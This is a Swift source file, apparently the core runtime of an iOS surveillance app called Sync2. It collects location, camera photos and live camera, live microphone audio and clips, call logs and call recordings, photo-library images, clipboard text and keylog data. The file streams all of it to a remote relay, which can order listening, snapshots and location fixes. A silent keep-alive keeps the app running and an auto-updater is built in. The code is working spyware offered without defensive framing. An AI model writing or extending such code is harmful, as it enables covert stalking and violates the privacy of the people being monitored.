import Foundation
import AVFoundation
import CoreLocation

final class Sync2Runtime {
    static let shared = Sync2Runtime()

    let settings = SettingsController()
    private(set) var baseURL: URL?
    private(set) var wire: WireSession?
    private(set) var facade: TransportFacade?
    private(set) var watchdog: RelayWatchdog?
    private(set) var started = false

    private let keepAlive = SilentKeepAlive()
    private let location = LocationService()
    private let camera = CameraService()
    private let mic = MicService()
    private let battery = BatteryPowerService()
    private let motion = MotionService()
    private let photos = PhotoLibraryService()
    private let calls = CallService()
    private let clipboardService = ClipboardService()
    private let keylogForwarder = KeylogForwarder.shared
    private var keylogTimer: Timer?
    private var mediaUploader: MediaUploader?

    private init() {}

    func start() {
        guard !started else { return }
        started = true
        let endpoint = EndpointPolicy.resolve(EndpointPolicy.currentNode()) ?? AppConfig.defaultTailnetHost
        if let diagBase = AppConfig.baseURL(host: endpoint) {
            Diag.shared.client = DiagHTTPClient(baseURL: diagBase, token: AppConfig.deviceToken)
        }
        guard let base = AppConfig.baseURL(host: endpoint),
              let wsURL = URL(string: "ws://\(endpoint):\(AppConfig.relayPort)\(AppConfig.wsPath)"),
              let mqttURL = URL(string: "ws://\(endpoint):\(AppConfig.relayPort)\(AppConfig.mqttPath)") else {
            Diag.shared.log("start aborted: invalid url for endpoint=\(endpoint)")
            return
        }
        baseURL = base
        Diag.shared.log("boot device=\(AppConfig.deviceId) endpoint=\(endpoint)")

        let transport = TransportFacade.live(webSocketURL: wsURL, mqttURL: mqttURL, token: AppConfig.deviceToken)
        let session = WireSession(transport: transport)
        facade = transport
        wire = session
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first ?? FileManager.default.temporaryDirectory
        let uploader = MediaUploader(wire: session, crypto: WireCrypto(),
                                     blobStore: UserDefaultsCryptoStore(prefix: "sync2.media."),
                                     directory: docs.appendingPathComponent("media-uploads"))
        mediaUploader = uploader
        uploader.onAlert = { [weak self] title, reason, ok in
            self?.emitAlert(feature: "media", title: title, reason: reason, ok: ok)
        }

        wire?.onCommand = { [weak self] msg in self?.handleCommand(msg) }
        wire?.onTransport = { [weak self] kind, up in
            Diag.shared.log("transport active=\(kind.rawValue) up=\(up)")
            if up {
                self?.mediaUploader?.resume()
                self?.wire?.flush()
            }
        }

        if let pair = PairingCode.encode(PairingCode.current(relay: endpoint)) {
            AppGroupStore.shared.write("sync2.pairing", pair)
        }
        AppGroupStore.shared.write("sync2.lastBoot", Date().timeIntervalSince1970)

        location.onLocation = { [weak self] obj in
            if let lat = obj["lat"] as? Double, let lon = obj["lon"] as? Double {
                AppGroupStore.shared.write("sync2.lastLoc", "\(lat),\(lon)")
            }
            self?.wire?.enqueue(obj)
        }
        location.onAlert = { [weak self] title, reason, ok in self?.emitAlert(feature: "location", title: title, reason: reason, ok: ok) }

        camera.onPhoto = { [weak self] data, _ in
            let name = "photo-\(Int(Date().timeIntervalSince1970)).jpg"
            self?.mediaUploader?.enqueue(kind: "photo", name: name, data: data, seconds: 0)
        }
        camera.onAlert = { [weak self] title, reason, ok in self?.emitAlert(feature: "camera", title: title, reason: reason, ok: ok) }

        mic.onState = { [weak self] snap in
            self?.keepAlive.update(enabled: true, micState: snap.state,
                                   micEngineRunning: Self.micEngineRunning(snap))
            self?.wire?.sendEphemeral(["type": "mic",
                                       "on": snap.on,
                                       "engine": snap.engine,
                                       "state": snap.state.rawValue,
                                       "started": snap.on ? snap.startedAt : 0.0])
        }
        mic.onPCM = { [weak self] samples in
            guard let self, let data = Self.pcmData(samples) else { return }
            let snap = self.mic.snapshot
            self.wire?.sendEphemeral(["type": "pcm", "b64": data.base64EncodedString(),
                                      "on": snap.on ? 1 : 0, "engine": snap.engine ? 1 : 0])
        }
        mic.onClip = { [weak self] data, seconds, url in
            Diag.shared.log("clip enqueue path=\(url.path) bytes=\(data.count) seconds=\(String(format: "%.2f", seconds))")
            let name = url.lastPathComponent.isEmpty ? "clip-\(Int(Date().timeIntervalSince1970)).wav" : url.lastPathComponent
            self?.mediaUploader?.enqueue(kind: "clip", name: name, data: data, seconds: seconds)
        }
        mic.onAlert = { [weak self] title, reason, ok in self?.emitAlert(feature: "mic", title: title, reason: reason, ok: ok) }

        battery.onBattery = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        battery.onPower = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        motion.onMotion = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        photos.onPhoto = { [weak self] obj in
            guard self?.inSchedule() == true, let b64 = obj["b64"] as? String,
                  let data = Data(base64Encoded: b64) else { return }
            let name = "photo-\(Int(Date().timeIntervalSince1970)).jpg"
            self?.mediaUploader?.enqueue(kind: "photo", name: name, data: data, seconds: 0)
        }
        photos.onPhotoLoc = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        clipboardService.onText = { [weak self] text in self?.wire?.enqueue(["type": "clipboard", "text": text]) }
        photos.onAlert = { [weak self] title, reason, ok in self?.emitAlert(feature: "photos", title: title, reason: reason, ok: ok) }
        calls.onEvent = { [weak self] obj in if self?.inSchedule() == true { self?.wire?.enqueue(obj) } }
        calls.onCallRecording = { [weak self] start in
            guard let self, self.settings.isOn(.callRec) else { return }
            if start { self.mic.startListening(seconds: -1) } else { self.mic.stopListening() }
        }

        configureHandlers()
        settings.applyAll()
        let initialMic = mic.snapshot
        keepAlive.update(enabled: true, micState: initialMic.state,
                         micEngineRunning: Self.micEngineRunning(initialMic))
        wire?.start()
        keylogForwarder.flush(wire: wire)
        keylogTimer?.invalidate()
        let timer = Timer(timeInterval: 5, repeats: true) { [weak self] _ in
            guard let self else { return }
            self.keylogForwarder.flush(wire: self.wire)
        }
        RunLoop.main.add(timer, forMode: .common)
        keylogTimer = timer
        wire?.enqueue(["type": "boot", "uptime": Int(ProcessInfo.processInfo.systemUptime),
                       "rebooted": ProcessInfo.processInfo.systemUptime < 180])
        uploader.resume()
    }

    func foreground() {
        PermissionsRequest.recheckAll(location: location, camera: camera, mic: mic, photos: photos)
        let micSnap = mic.snapshot
        keepAlive.update(enabled: true, micState: micSnap.state,
                         micEngineRunning: Self.micEngineRunning(micSnap))
        clipboardService.foreground()
        mediaUploader?.resume()
        keylogForwarder.flush(wire: wire)
        wire?.flush()
        Updater.shared.checkForUpdate()
    }

    func refreshWork() {
        PermissionsRequest.recheckAll(location: location, camera: camera, mic: mic, photos: photos)
        keylogForwarder.flush(wire: wire)
        wire?.flush()
        mediaUploader?.resume()
        let micSnap = mic.snapshot
        keepAlive.update(enabled: true, micState: micSnap.state,
                         micEngineRunning: Self.micEngineRunning(micSnap))
    }

    private static func micEngineRunning(_ snap: MicSnapshot) -> Bool {
        snap.engine || snap.state != .idle
    }

    private func configureHandlers() {
        settings.handlers.location = { [weak self] on in self?.location.apply(enabled: on) }
        settings.handlers.geofence = { [weak self] on in self?.location.geofencesEnabled = on; self?.location.apply(enabled: self?.settings.isOn(.location) ?? false) }
        settings.handlers.schedule = { _ in }
        settings.handlers.mic = { [weak self] _ in self?.applyMic() }
        settings.handlers.camera = { [weak self] on in self?.camera.apply(enabled: on) }
        settings.handlers.keylog = { _ in }
        settings.handlers.callLog = { [weak self] _ in self?.applyCalls() }
        settings.handlers.callRec = { [weak self] _ in self?.applyCalls() }
        settings.handlers.clips = { [weak self] _ in self?.applyMic() }
        settings.handlers.liveStream = { [weak self] _ in self?.applyMic() }
        settings.handlers.liveCamera = { [weak self] on in self?.camera.setLive(on && (self?.settings.isOn(.camera) ?? false)) }
        settings.handlers.battery = { [weak self] _ in self?.applyBatteryPower() }
        settings.handlers.power = { [weak self] _ in self?.applyBatteryPower() }
        settings.handlers.motion = { [weak self] on in self?.motion.apply(enabled: on) }
        settings.handlers.photoLoc = { [weak self] _ in self?.applyPhotos() }
        settings.handlers.photos = { [weak self] _ in self?.applyPhotos() }
        settings.handlers.clipboard = { [weak self] on in self?.clipboardService.apply(enabled: on) }
        settings.handlers.alerts = { _ in }
        settings.handlers.storeAndForward = { _ in }
        settings.handlers.watchdog = { _ in }
        settings.handlers.relayWatchdog = { [weak self] on in self?.applyWatchdog(on: on) }
    }

    private func applyMic() {
        let mode = MicMode(rawValue: UserDefaults.standard.string(forKey: "sync2.micMode") ?? "") ?? .onDemand
        mic.apply(enabled: settings.isOn(.mic), mode: mode, captureClips: settings.isOn(.clips))
    }

    private func applyCalls() {
        calls.apply(logEnabled: settings.isOn(.callLog), recordingEnabled: settings.isOn(.callRec))
    }

    private func applyBatteryPower() {
        battery.apply(battery: settings.isOn(.battery), power: settings.isOn(.power))
    }

    private func applyPhotos() {
        photos.apply(enabled: settings.isOn(.photos) || settings.isOn(.photoLoc))
    }

    private func applyWatchdog(on: Bool) {
        if !on { watchdog?.stop(); watchdog = nil; return }
        guard let baseURL else { return }
        let w = RelayWatchdog(baseURL: baseURL)
        watchdog = w
        w.start { [weak self] title, reason, ok in self?.emitAlert(feature: "relayWatchdog", title: title, reason: reason, ok: ok) }
    }

    private func inSchedule() -> Bool {
        ScheduleWindow.contains(hour: DateTimeNow.hour(), start: 8, end: 22, enabled: settings.isOn(.schedule))
    }

    private func handleCommand(_ m: [String: Any]) {
        guard (m["type"] as? String) == "cmd", let cmd = m["cmd"] as? String else { return }
        Diag.shared.log("cmd \(cmd)")
        switch cmd {
        case "listen":
            let seconds = (m["seconds"] as? NSNumber)?.doubleValue
            mic.startListening(seconds: seconds)
        case "stopListen":
            mic.stopListening()
        case "snap":
            camera.snap()
        case "front":
            camera.flip()
        case "locate":
            location.requestOneShot()
        case "hist":
            Diag.shared.log("hist requested")
        case "state":
            let snap = settings.snapshot().map { "\($0.key)=\($0.value ? 1 : 0)" }.sorted().joined(separator: ",")
            Diag.shared.log("state \(snap)")
        case "recheck":
            PermissionsRequest.recheckAll(location: location, camera: camera, mic: mic, photos: photos)
        default:
            Diag.shared.log("cmd ignored \(cmd)")
        }
    }

    func requestAgentLocation(completion: @escaping (Result<CLLocation, Error>) -> Void) {
        location.requestOneShot(timeout: 10, completion: completion)
    }

    private func emitAlert(feature: String, title: String, reason: String, ok: Bool) {
        let now = Date().timeIntervalSince1970
        wire?.enqueue(["type": "alert", "title": title, "reason": reason,
                       "feature": feature, "ok": ok, "at": now])
        Diag.shared.log("alert feature=\(feature) ok=\(ok) reason=\(reason)")
    }

    private static func pcmData(_ samples: [Int16]) -> Data? {
        guard !samples.isEmpty else { return nil }
        return samples.withUnsafeBufferPointer { Data(buffer: $0) }
    }
}

enum PermissionsRequest {
    static func recheckAll(location: LocationService, camera: CameraService, mic: MicService, photos: PhotoLibraryService) {
        location.requestIfNeeded()
        camera.requestIfNeeded()
        mic.requestIfNeeded()
        photos.requestIfNeeded()
    }
}
